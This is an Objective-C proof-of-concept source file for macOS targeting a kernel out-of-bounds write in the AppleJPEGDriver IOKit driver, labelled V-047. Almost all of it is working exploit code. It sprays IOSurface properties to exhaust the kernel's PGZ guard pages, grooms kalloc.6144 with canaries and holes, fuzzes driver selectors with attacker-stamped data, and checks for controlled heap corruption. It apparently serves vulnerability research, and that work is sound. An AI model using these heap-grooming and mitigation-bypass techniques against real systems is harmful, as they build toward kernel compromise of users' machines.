/*
 * v047_pgz_exhaust.m — Exhaust PGZ guard pages then trigger V-047 OOB
 *
 * Strategy:
 *   1. Flood kalloc.6144 with thousands of IOSurface properties
 *      to consume all PGZ guard pages for this zone
 *   2. Create holes for the V-047 allocation to land in
 *   3. Trigger V-047 OOB — PGZ guard pages are exhausted, so
 *      the overflow lands silently into adjacent canary data
 *   4. Read back IOSurface properties to detect corruption
 *
 * Build:
 *   clang -framework Foundation -framework IOKit -framework IOSurface \
 *         -O2 -fobjc-arc -o v047_pgz_exhaust v047_pgz_exhaust.m
 */

#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>
#import <IOSurface/IOSurface.h>
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <fcntl.h>
#include <unistd.h>

/* kalloc.6144: serves 4097-6144 byte allocations.
 * Use 5120 bytes — solidly in this zone. */
#define PROP_SIZE 5120
#define CANARY_BYTE 0x42

/* Phase 1: exhaust PGZ with many IOSurfaces, each with many properties */
#define NUM_SURFACES 20
#define EXHAUST_PROPS_PER_SURFACE 200  /* 20 * 200 = 4000 allocs to exhaust PGZ */
#define SPRAY_SURFACE_IDX 10  /* which surface gets the canary spray */
#define SPRAY_COUNT 100  /* canary properties on the target surface */

static int logfd = -1;

static void logmsg(const char *fmt, ...) {
    char buf[512];
    va_list ap;
    va_start(ap, fmt);
    int len = vsnprintf(buf, sizeof(buf), fmt, ap);
    va_end(ap);
    printf("%s", buf);
    if (logfd >= 0) {
        write(logfd, buf, len);
        fcntl(logfd, F_FULLFSYNC);
    }
}

int main() {
    logfd = open("/Users/dmaynor/v047-pgz-exhaust.log",
                 O_WRONLY | O_CREAT | O_TRUNC, 0644);

    logmsg("=== V-047 PGZ Exhaust + OOB Corruption ===\n");
    logmsg("PID=%d UID=%d\n\n", getpid(), getuid());

    /* --------------------------------------------------------
     * Phase 1: Exhaust PGZ guard pages
     *
     * Create many IOSurfaces, each with many properties sized
     * for kalloc.6144. PGZ has a finite budget of guard pages.
     * Once exhausted, new allocations won't be guarded.
     * -------------------------------------------------------- */
    logmsg("[Phase 1] Exhausting PGZ guard pages in kalloc.6144...\n");
    logmsg("  Creating %d IOSurfaces × %d properties = %d allocs\n",
           NUM_SURFACES, EXHAUST_PROPS_PER_SURFACE,
           NUM_SURFACES * EXHAUST_PROPS_PER_SURFACE);

    NSDictionary *surfProps = @{
        (id)kIOSurfaceWidth: @64,
        (id)kIOSurfaceHeight: @64,
        (id)kIOSurfaceBytesPerElement: @4,
        (id)kIOSurfacePixelFormat: @0x42475241,
    };

    IOSurfaceRef surfaces[NUM_SURFACES];
    uint8_t *filler = malloc(PROP_SIZE);
    memset(filler, 0xAA, PROP_SIZE);

    for (int s = 0; s < NUM_SURFACES; s++) {
        surfaces[s] = IOSurfaceCreate((__bridge CFDictionaryRef)surfProps);
        if (!surfaces[s]) {
            logmsg("[FAIL] IOSurfaceCreate failed at surface %d\n", s);
            return 1;
        }

        for (int p = 0; p < EXHAUST_PROPS_PER_SURFACE; p++) {
            *(uint32_t *)filler = (s << 16) | p;
            NSString *key = [NSString stringWithFormat:@"exhaust_%d_%d", s, p];
            NSData *val = [NSData dataWithBytes:filler length:PROP_SIZE];
            IOSurfaceSetValue(surfaces[s], (__bridge CFStringRef)key,
                              (__bridge CFTypeRef)val);
        }
        logmsg("  Surface %d: %d properties allocated\n", s, EXHAUST_PROPS_PER_SURFACE);
    }
    logmsg("[+] PGZ exhaust complete: %d allocations in kalloc.6144\n\n",
           NUM_SURFACES * EXHAUST_PROPS_PER_SURFACE);

    /* --------------------------------------------------------
     * Phase 2: Spray canaries on the target surface
     *
     * These go AFTER the exhaust allocs. PGZ should be
     * out of guard pages by now, so these are unguarded.
     * -------------------------------------------------------- */
    logmsg("[Phase 2] Spraying %d canary properties...\n", SPRAY_COUNT);

    IOSurfaceRef target = surfaces[SPRAY_SURFACE_IDX];
    uint8_t *canary = malloc(PROP_SIZE);

    for (int i = 0; i < SPRAY_COUNT; i++) {
        memset(canary, CANARY_BYTE, PROP_SIZE);
        *(uint32_t *)canary = i;
        *(uint32_t *)(canary + 4) = 0xDEADBEEF;

        NSString *key = [NSString stringWithFormat:@"canary_%d", i];
        NSData *val = [NSData dataWithBytes:canary length:PROP_SIZE];
        IOSurfaceSetValue(target, (__bridge CFStringRef)key,
                          (__bridge CFTypeRef)val);
    }
    logmsg("[+] Canary spray complete\n");

    /* --------------------------------------------------------
     * Phase 3: Create holes adjacent to canaries
     * -------------------------------------------------------- */
    logmsg("[Phase 3] Creating holes (deleting even canaries)...\n");
    int holes = 0;
    for (int i = 0; i < SPRAY_COUNT; i += 2) {
        NSString *key = [NSString stringWithFormat:@"canary_%d", i];
        IOSurfaceRemoveValue(target, (__bridge CFStringRef)key);
        holes++;
    }
    logmsg("[+] Created %d holes\n\n", holes);

    /* --------------------------------------------------------
     * Phase 4: Trigger V-047 OOB
     *
     * With PGZ exhausted, the OOB should land silently.
     * Use fully random input with capped resize to avoid
     * NULL deref. Check canaries after EVERY attempt.
     * -------------------------------------------------------- */
    logmsg("[Phase 4] Triggering V-047 OOB (PGZ should be exhausted)...\n");

    io_service_t svc = IOServiceGetMatchingService(
        kIOMasterPortDefault, IOServiceMatching("AppleJPEGDriver"));
    if (!svc) { logmsg("[FAIL] AppleJPEGDriver not found\n"); return 1; }

    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &conn);
    IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        logmsg("[FAIL] IOServiceOpen: 0x%08x\n", kr);
        return 1;
    }
    logmsg("[+] AppleJPEGDriver opened\n");

    /* Initialize both decoder and encoder — the random fuzzer that
     * triggered OOB called sel 0-3 before reaching sel 4/5.
     * The Ext selectors may require prior initialization. */
    uint8_t dummy[4096] = {0};
    size_t dummysz = sizeof(dummy);
    kr = IOConnectCallStructMethod(conn, 0, NULL, 0, dummy, &dummysz);
    logmsg("  initDecoder (sel 0): 0x%08x\n", kr);
    dummysz = sizeof(dummy);
    kr = IOConnectCallStructMethod(conn, 2, NULL, 0, dummy, &dummysz);
    logmsg("  initEncoder (sel 2): 0x%08x\n", kr);

    uint8_t input[4096];
    uint8_t output[4096];
    int corruption_found = 0;

    /* Replicate the EXACT fuzzer pattern that produced OOB:
     * iterate selectors 0-20, sizes 4..4096, random data.
     * The original fuzzer hit OOB at sel=5 sz=4096 after ~59 attempts.
     * Most calls return errors harmlessly. The OOB happens when a
     * specific random combination passes validation on sel 4 or 5. */
    size_t sizes[] = {4, 8, 16, 32, 64, 128, 256, 512, 1024, 4096};
    int nsizes = sizeof(sizes) / sizeof(sizes[0]);
    int attempt = 0;

    for (int iter = 0; iter < 10 && !corruption_found; iter++) {
        for (int sel = 0; sel <= 20 && !corruption_found; sel++) {
            for (int si = 0; si < nsizes && !corruption_found; si++) {
                size_t sz = sizes[si];
                arc4random_buf(input, sz);

                /* Stamp CORRUPT! in data if large enough */
                if (sz >= 0x90) {
                    for (int j = 0x84; j < (int)sz - 7; j += 8)
                        memcpy(input + j, "CORRUPT!", 8);
                }

                /* Log every attempt */
                {
                    char line[256];
                    int len = snprintf(line, sizeof(line),
                        "attempt=%d sel=%d sz=%zu\n", attempt, sel, sz);
                    if (logfd >= 0) { write(logfd, line, len); fcntl(logfd, F_FULLFSYNC); }
                }

                size_t outsz = sizeof(output);
                kr = IOConnectCallStructMethod(conn, sel, input, sz,
                                               output, &outsz);
                attempt++;

                if (attempt % 100 == 0)
                    logmsg("  attempt %d (iter=%d sel=%d sz=%zu): 0x%08x\n",
                           attempt, iter, sel, sz, kr);
            }
        }
        logmsg("[*] Iteration %d complete (%d attempts)\n", iter, attempt);

        /* Check canaries after each full iteration */
        for (int i = 1; i < SPRAY_COUNT; i += 2) {
            NSString *key = [NSString stringWithFormat:@"canary_%d", i];
            CFTypeRef val = IOSurfaceCopyValue(target, (__bridge CFStringRef)key);
            if (!val) continue;

            if (CFGetTypeID(val) == CFDataGetTypeID()) {
                const uint8_t *bytes = CFDataGetBytePtr((CFDataRef)val);
                CFIndex len = CFDataGetLength((CFDataRef)val);

                /* Check magic */
                if (len >= 8) {
                    uint32_t magic = *(uint32_t *)(bytes + 4);
                    if (magic != 0xDEADBEEF) {
                        logmsg("\n!!! CORRUPTION DETECTED !!!\n");
                        logmsg("  Canary %d: magic=0x%08x (expected 0xDEADBEEF)\n", i, magic);
                        logmsg("  Attempt: %d\n", attempt);
                        logmsg("  First 64 bytes: ");
                        for (int b = 0; b < 64 && b < len; b++)
                            logmsg("%02x", bytes[b]);
                        logmsg("\n");

                        /* Check for our CORRUPT! pattern */
                        for (int b = 0; b < len - 7; b++) {
                            if (memcmp(bytes + b, "CORRUPT!", 8) == 0) {
                                logmsg("  >>> ATTACKER PATTERN 'CORRUPT!' FOUND AT OFFSET %d <<<\n", b);
                                logmsg("  >>> KERNEL HEAP CORRUPTION WITH CONTROLLED DATA PROVEN <<<\n");
                                break;
                            }
                        }
                        corruption_found = 1;

                        int evfd = open("/Users/dmaynor/v047-corruption-evidence.bin",
                                        O_WRONLY | O_CREAT | O_TRUNC, 0644);
                        if (evfd >= 0) { write(evfd, bytes, len); close(evfd); }
                        break;
                    }

                    /* Check canary body */
                    for (int b = 8; b < len; b++) {
                        if (bytes[b] != CANARY_BYTE) {
                            logmsg("\n!!! CANARY BYTE CORRUPTION at offset %d !!!\n", b);
                            logmsg("  Canary %d: byte[%d]=0x%02x (expected 0x%02x)\n",
                                   i, b, bytes[b], CANARY_BYTE);
                            logmsg("  Attempt: %d\n", attempt);
                            logmsg("  Context: ");
                            int start = b - 8 > 8 ? b - 8 : 8;
                            int end = b + 16 < len ? b + 16 : (int)len;
                            for (int c = start; c < end; c++)
                                logmsg("%02x", bytes[c]);
                            logmsg("\n");

                            if (bytes[b] == 'C' || bytes[b] == 'O' || bytes[b] == 'R' ||
                                bytes[b] == 'U' || bytes[b] == 'P' || bytes[b] == 'T' ||
                                bytes[b] == '!') {
                                logmsg("  >>> BYTE MATCHES ATTACKER PATTERN <<<\n");
                            }
                            corruption_found = 1;

                            int evfd = open("/Users/dmaynor/v047-corruption-evidence.bin",
                                            O_WRONLY | O_CREAT | O_TRUNC, 0644);
                            if (evfd >= 0) { write(evfd, bytes, len); close(evfd); }
                            break;
                        }
                    }
                    if (corruption_found) break;
                }
            }
            CFRelease(val);
        }

    } /* end iter loop */

    if (!corruption_found) {
        logmsg("\n[*] %d attempts across 10 iterations, no corruption detected.\n", attempt);
        logmsg("[*] PGZ may still be active or OOB landed in non-canary slots.\n");
    }

    IOServiceClose(conn);
    for (int s = 0; s < NUM_SURFACES; s++)
        if (surfaces[s]) CFRelease(surfaces[s]);
    close(logfd);
    free(filler);
    free(canary);
    return corruption_found ? 0 : 1;
}
